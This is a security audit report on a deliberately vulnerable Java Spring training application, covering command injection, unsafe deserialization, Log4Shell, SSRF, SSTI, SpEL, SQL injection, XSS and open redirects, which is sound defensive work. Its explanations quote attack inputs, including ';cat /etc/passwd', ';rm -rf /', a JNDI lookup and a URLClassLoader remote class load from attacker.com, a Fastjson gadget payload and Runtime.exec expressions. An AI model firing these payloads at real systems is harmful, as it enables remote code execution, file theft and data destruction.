
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI Service Exposure

- **File**: `src/main/java/org/joychou/RMI/Server.java`:19-22
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
Server obj = new Server();
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI server exports a remote object and binds it to the registry on port 1099 without any authentication or access control checks. Any network client that can reach the RMI registry can look up and invoke the exported remote object. While the current `Hello` interface only exposes a benign `sayHello()` method, this pattern is inherently dangerous: if the interface is later extended with sensitive operations, or if the RMI infrastructure is targeted via deserialization attacks (e.g., gadget chain exploits against the Java RMI layer), there are no defenses in place. Additionally, the RMI registry is created without a `RMISecurityManager`, providing no sandboxing for any code loaded via RMI.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter

- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string passed to `sh -c` without any sanitization. An attacker can inject arbitrary OS commands using shell metacharacters. For example, `GET /codeinject?filepath=/tmp;cat /etc/passwd` causes the server to execute `cat /etc/passwd`, and `GET /codeinject?filepath=/tmp;rm -rf /` could destroy the filesystem. This grants full remote code execution on the server.

---

### [CRITICAL] OS Command Injection via `Host` header

- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `Host` HTTP header is read and concatenated directly into a shell command without sanitization. An attacker can send a crafted `Host` header such as `hacked;cat /etc/passwd` to inject and execute arbitrary commands on the server. This is especially dangerous because the `Host` header is often set by clients and may bypass naive network-level input validation.

---

### [MEDIUM] OS Command Injection via blacklist-based filter bypass

- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The `/codeinject/sec` endpoint relies on `SecurityUtil.cmdFilter(filepath)` (a blacklist/blocklist approach) to sanitize input before passing it to a shell command. Blacklist-based command filters are routinely bypassed using techniques such as alternative shell metacharacters (`$()`, backticks, `%0a`), encoding tricks, or uncommon command separators not covered by the filter. The filtered value is still concatenated into a `sh -c` command string, so any filter bypass results in full command injection.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration – Arbitrary Origin Reflection with Credentials

- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint directly reflects the attacker-controlled `Origin` request header into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials: true`. An attacker can host a malicious page that issues a cross-origin request to this endpoint; the victim's browser will include the victim's cookies (because credentials are allowed) and the server will respond with the attacker's origin in the ACAO header, causing the browser to grant the attacker's JavaScript full read access to the response—including the victim's sensitive data (`info` containing name and phone number). This is a textbook CORS misconfiguration enabling cross-origin data theft.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization of User-Controlled Cookie

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
```
- **Explanation**: The application takes a user-supplied cookie (`Constants.REMEMBER_ME_COOKIE`), Base64-decodes it, and directly deserializes it using a standard `ObjectInputStream` without any class filtering or integrity check (e.g., signing). An attacker can craft a malicious serialized object (using tools like `ysoserial` with gadgets like Commons-Collections) to achieve Remote Code Execution (RCE) on the server.

### [CRITICAL] Jackson Deserialization of Untrusted Data with Default Typing

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping("/jackson")
    public void Jackson(String payload) {
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `Jackson` endpoint accepts a `payload` string and deserializes it using an `ObjectMapper` configured with `enableDefaultTyping()`. This configuration allows the JSON input to specify the Java class to instantiate. An attacker can supply a malicious JSON payload (e.g., using `com.sun.rowset.JdbcRowSetImpl` for JNDI injection) to instantiate arbitrary classes, leading to Remote Code Execution.

### [MEDIUM] Information Leakage via Exception Handling

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:81`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (InvalidClassException e) {
            logger.info(e.toString());
            return e.toString();
        }
```
- **Explanation**: The `rememberMeBlackClassCheck` method catches `InvalidClassException` and returns the exception string directly to the user. This can leak internal application details, such as the names of classes being blocked or internal package structures, which aids attackers in refining their exploits.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization of Untrusted Input (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
        } catch (Exception e) {
            return e.toString();
        }
    }
```
- **Explanation**: The `Deserialize` endpoint takes raw, user-controlled HTTP POST body input (`params`) and passes it directly to `JSON.parseObject()` without any safeMode configuration, class allowlist, or `AutoType` restrictions. An attacker can craft a malicious JSON payload using the `@type` field to instantiate arbitrary classes on the classpath. As demonstrated in the `main` method of the same file (line 32), a `TemplatesImpl` gadget chain payload is known to work against this code. By sending a crafted payload such as:

```json
{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["<malicious bytecode>"],"_name":"lightless","_tfactory":{},"_outputProperties":{}}
```

an attacker achieves **Remote Code Execution** on the server. The `@type` mechanism in Fastjson (AutoType) allows deserialization of arbitrary Java objects, and without `safeMode` or an explicit deny-list, this is trivially exploitable. This is one of the most well-known and widely exploited vulnerability classes in Fastjson.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method uses `file.getOriginalFilename()` directly to construct the destination path without any sanitization. An attacker can supply a filename containing directory traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../../webapp/js/shell.js`). This allows writing arbitrary files to any location on the server's filesystem with the application's permissions, potentially leading to remote code execution (e.g., by overwriting JSP files, writing to cron directories, or modifying configuration files).

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
redirectAttributes.addFlashAttribute("message",
        "You successfully uploaded '" + UPLOADED_FOLDER + file.getOriginalFilename() + "'");
```
- **Explanation**: The application takes the user-supplied filename via `file.getOriginalFilename()` and concatenates it directly into a flash attribute message. If the `uploadStatus` view renders this message without proper context-aware escaping (which is common for flash messages intended to be informational), an attacker can upload a file with a malicious name (e.g., `test<img src=x onerror=alert(1)>.jpg`) to execute arbitrary JavaScript in the context of the victim's browser.

### [MEDIUM] Path Traversal in Picture Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the `uploadPicture` method enforces a file extension whitelist and content checks, it fails to sanitize the `multifile.getOriginalFilename()` before using it to construct the file path. An attacker can use a filename like `../../../../tmp/evil.jpg` or `....//....//etc/passwd.jpg`. The suffix check (`.jpg`) would pass because the string ends in `.jpg`, but `Paths.get` resolves the `../` sequences, allowing the file to be written outside the intended `/tmp/` directory.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via JWT Claim

- **File**: `src/main/java/org/joychou/controller/Jwt.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `nickname` variable is extracted from the `USER_COOKIE` (a JWT) and is directly concatenated into the HTTP response without any output encoding or sanitization. If an attacker can influence the content of the JWT (e.g., by exploiting a weak signing key to forge a token, or if the application allows user-controlled data in the JWT claims), they can inject malicious JavaScript (e.g., `<script>alert(1)</script>`) into the `nickname` field. When a victim visits the `/jwt/getName` endpoint, the script executes in their browser, leading to session hijacking or other client-side attacks.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI Injection via Unsanitized User Input

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:20
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` parameter is taken directly from the HTTP request and passed unsanitized to `logger.error()`. If the application uses a vulnerable version of Log4j2 (< 2.15.0), an attacker can supply a JNDI lookup payload such as `${jndi:ldap://attacker.com/exploit}` as the `token` value. Log4j2 will resolve this expression, causing the server to make an outbound LDAP/RMI connection to an attacker-controlled server, which can return a malicious class that achieves **remote code execution (RCE)**. This is the well-known **Log4Shell** vulnerability (CVE-2021-44228). The comment on line 14 even documents the attack URL, confirming this is an intentionally vulnerable endpoint.

### [MEDIUM] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:21
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
return token;
```
- **Explanation**: The `token` parameter is returned directly in the HTTP response body without any output encoding or sanitization. Although `@RestController` defaults to `text/plain` content type (which mitigates browser rendering of HTML), if a `Content-Type` header is set to `text/html` (e.g., via content negotiation, a filter, or a future code change), an attacker could inject arbitrary JavaScript via a crafted URL such as `/log4j?token=<script>alert(1)</script>`, leading to reflected XSS.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal via Unsanitized User Input

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
- **Explanation**: The `/path_traversal/vul` endpoint accepts a user-supplied `filepath` parameter and passes it directly to `getImgBase64()` without any validation or sanitization. Inside `getImgBase64()`, the path is used to construct a `File` object and read its contents via `Files.readAllBytes()`. An attacker can use directory traversal sequences (e.g., `?filepath=../../../../etc/passwd`) to escape the intended directory and read arbitrary files from the server's filesystem. The file contents are returned as a Base64-encoded string, making it trivial for the attacker to decode and view sensitive data such as `/etc/passwd`, application configuration files, source code, or secrets.

### [MEDIUM] Sensitive Information Disclosure via Log Injection

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:40`
- **CWE**: CWE-532
- **Evidence**:
```java
logger.info("Working directory: " + System.getProperty("user.dir"));
logger.info("File path: " + imgFile);
```
- **Explanation**: The application logs the server's working directory and the user-supplied file path on every request. The working directory reveals internal filesystem structure useful for crafting targeted path traversal attacks. Additionally, the user-controlled `imgFile` value is logged without sanitization, enabling log injection attacks (e.g., injecting fake log entries or exploiting log aggregation systems).

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress Expression Language Injection (RCE)

- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22`
- **CWE**: CWE-95 (Eval Injection / Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint reads the raw HTTP request body and passes it directly to `ExpressRunner.execute()` as a QLExpress expression to be evaluated, with **no sanitization, no allowlisting, and no security restrictions**. An attacker can send a crafted expression in the request body to achieve **Remote Code Execution**. As the code comment itself demonstrates, an attacker can use `java.net.URLClassLoader` to load and instantiate arbitrary remote classes:

```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```

This allows arbitrary code execution on the server, including reading/writing files, spawning processes, exfiltrating data, or pivoting into the internal network. The `QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` sandbox present in the `/sec` endpoint is **not applied** here, leaving the full power of the expression engine available to the attacker.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is taken directly from the HTTP request and passed unsanitized to `Runtime.getRuntime().exec()`. An attacker can execute arbitrary operating system commands on the server with the privileges of the application process.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is passed directly into a shell execution array (`/bin/sh -c`). This allows an attacker to inject and execute arbitrary shell commands on the host system.

### [CRITICAL] Remote Code Execution via Script Engine Injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is embedded directly into a JavaScript `load()` call without sanitization. An attacker can supply a URL to a remote malicious script (or break out of the string literal) which is then executed by the Nashorn engine, leading to full Remote Code Execution.

### [CRITICAL] Remote Code Execution via Unsafe YAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: The `content` parameter is deserialized using `Yaml.load()` without a `SafeConstructor`. SnakeYAML allows the instantiation of arbitrary Java classes via YAML tags (e.g., `!!javax.script.ScriptEngineManager`). An attacker can craft a malicious YAML payload to execute arbitrary code on the server.

### [CRITICAL] Remote Code Execution via Groovy Script Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is passed directly to `GroovyShell.evaluate()`. Since Groovy is a dynamic language that can access Java classes, an attacker can submit arbitrary Groovy code (e.g., `"cmd".execute()`) to achieve full Remote Code Execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC Statement

- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without any sanitization or parameterization. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`) to dump all records, bypass authentication, or execute destructive commands. The query results—including usernames and passwords—are returned directly to the attacker.

---

### [CRITICAL] SQL Injection via Incorrect PreparedStatement Usage

- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built via string concatenation *before* being passed to `prepareStatement()`. Since no `?` placeholder is used and no `setString()` call binds the parameter, the injection is fully effective. An attacker can inject arbitrary SQL through the `username` parameter, identical to the `Statement`-based vulnerability.

---

### [HIGH] Sensitive Data Exposure — Plaintext Passwords Returned in HTTP Response

- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The endpoint retrieves the `password` column from the database and returns it in the HTTP response body in plaintext. Even without SQL injection, any caller of `/sqli/jdbc/vuln` or `/sqli/jdbc/sec` receives user credentials. Combined with the SQL injection, an attacker can exfiltrate all passwords in the database.

---

### [HIGH] SQL Injection via MyBatis Dynamic Query (Vulnerable Mapper Methods)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The controller passes unsanitized user input to MyBatis mapper methods named `findByUserNameVuln01`, `findByUserNameVuln02`, and `findByUserNameVuln03`. Based on the naming convention and the documented example payloads in the comments (e.g., `joychou' or '1'='1`), these mappers use MyBatis `${}` interpolation (string substitution) rather than `#{}` (parameterized binding), making them vulnerable to SQL injection. The `sort` parameter at line 202 is similarly vulnerable for ORDER BY injection.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via URLConnection

- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` without any validation or allowlisting. An attacker can supply arbitrary URLs (e.g., `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/`) to read local files or access internal services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via HttpURLConnection

- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpURLConnection` without validation. An attacker can use this to make requests to internal resources or read local files.

### [CRITICAL] Server-Side Request Forgery (SSRF) via openStream

- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
        // ...
    }
```
- **Explanation**: The `url` parameter is used to create a `URL` object and open a stream without validation. This allows an attacker to read arbitrary files (e.g., `file:///etc/passwd`) or scan internal networks, with the content returned to the user.

### [CRITICAL] Server-Side Request Forgery (SSRF) via HttpAsyncClients

- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpAsyncClients` without validation, allowing an attacker to perform SSRF attacks against internal services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via RestTemplate

- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed to `httpService` without validation. Even though redirects are banned in this specific method, the initial request can still target internal IP addresses or localhost services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via RestTemplate

- **File**: `src/main/java/org/joychou/controller/SSRF.java:285`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed to `httpService` without validation. This allows an attacker to perform SSRF attacks, potentially following redirects to bypass simple checks if they existed.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Hutool

- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtil.get` (Hutool library) without validation. This allows an attacker to make arbitrary HTTP requests from the server.

### [HIGH] DNS Rebinding Vulnerability in SSRF Protection

- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-350
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The code explicitly sets the DNS cache TTL to 0 (`networkaddress.cache.negative.ttl`), facilitating DNS Rebinding attacks. An attacker can use a domain that resolves to a safe IP during `checkSSRFWithoutRedirect` and then re-resolves to an internal IP (like 127.0.0.1) when `HttpUtil.get` is called, bypassing the check.

### [MEDIUM] HTTP Response Header Injection

- **File**: `src/main/java/org/joychou/controller/SSRF.java:125`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `downLoadImgFileName` is derived from the user-controlled `url` parameter. If `WebUtils` does not sanitize CRLF characters (`\r`, `\n`), an attacker can inject additional HTTP headers or split the response.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution

- **File**: `src/main/java/org/joychou/controller/SSTI.java`:37
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The application takes the user-supplied `template` parameter directly from the HTTP request and passes it to `Velocity.evaluate()` without any sanitization or validation. This allows an attacker to inject arbitrary Apache Velocity template code. Since Velocity templates can access Java classes and methods (e.g., via `$class.inspect("java.lang.Runtime")` or `$e.getClass().forName(...)`), an attacker can execute arbitrary system commands on the server, leading to full Remote Code Execution (RCE). The code comments even provide a Proof of Concept (PoC) URL demonstrating how to open a calculator on the host.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via Unrestricted Evaluation Context

- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The user-supplied `value` parameter is passed directly into `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext` (implicit when no context is provided). This context allows access to all Java types and methods. An attacker can inject arbitrary SpEL expressions such as `T(java.lang.Runtime).getRuntime().exec('...')` to achieve **Remote Code Execution** on the server.

---

### [CRITICAL] SpEL Injection via Template Parsing with StandardEvaluationContext

- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The user-supplied `value` is parsed as a SpEL template (using `TemplateParserContext`, which expects `#{...}` delimiters) and evaluated with a `StandardEvaluationContext`. This context grants full access to Java classes and methods. An attacker can inject expressions like `#{T(java.lang.Runtime).getRuntime().exec('touch /tmp/pwned')}` to execute arbitrary system commands, resulting in **Remote Code Execution**.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is taken directly from user input and concatenated into the Spring `redirect:` view prefix with no validation. An attacker can supply an absolute URL (e.g., `?url=https://evil.com`) to redirect victims to a malicious site. This can be used in phishing attacks where the initial link appears to originate from a trusted domain.

---

### [HIGH] Open Redirect via `response.setHeader("Location", ...)`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY);
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-supplied `url` parameter is set directly as the `Location` header in a 301 response without any validation or whitelist check. An attacker can craft a link like `/urlRedirect/setHeader?url=https://evil.com` to redirect users to an arbitrary external site, facilitating phishing or credential theft.

---

### [HIGH] Open Redirect via `response.sendRedirect()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without any validation. An attacker can redirect users to an arbitrary external domain (e.g., `?url=https://evil.com`), enabling phishing attacks that leverage the trust of the originating domain.

---

### [MEDIUM] Path Traversal via `request.getRequestDispatcher()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```java
@RequestMapping("/forward")
@ResponseBody
public static void forward(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    RequestDispatcher rd = request.getRequestDispatcher(url);
    try {
        rd.forward(request, response);
    } catch (Exception e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `request.getRequestDispatcher()` without normalization or validation. An attacker can use path traversal sequences (e.g., `?url=../../WEB-INF/web.xml`) to access internal application resources that should not be reachable. Depending on the servlet container, this may expose sensitive configuration files, class definitions, or internal endpoints.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes the `xss` request parameter and returns it directly in the HTTP response body without any sanitization or encoding. An attacker can craft a URL like `http://localhost:8080/xss/reflect?xss=<script>alert(1)</script>`. When a victim visits this URL, the browser executes the injected script in the context of the victim's session, allowing the attacker to steal cookies, session tokens, or perform actions on behalf of the user.

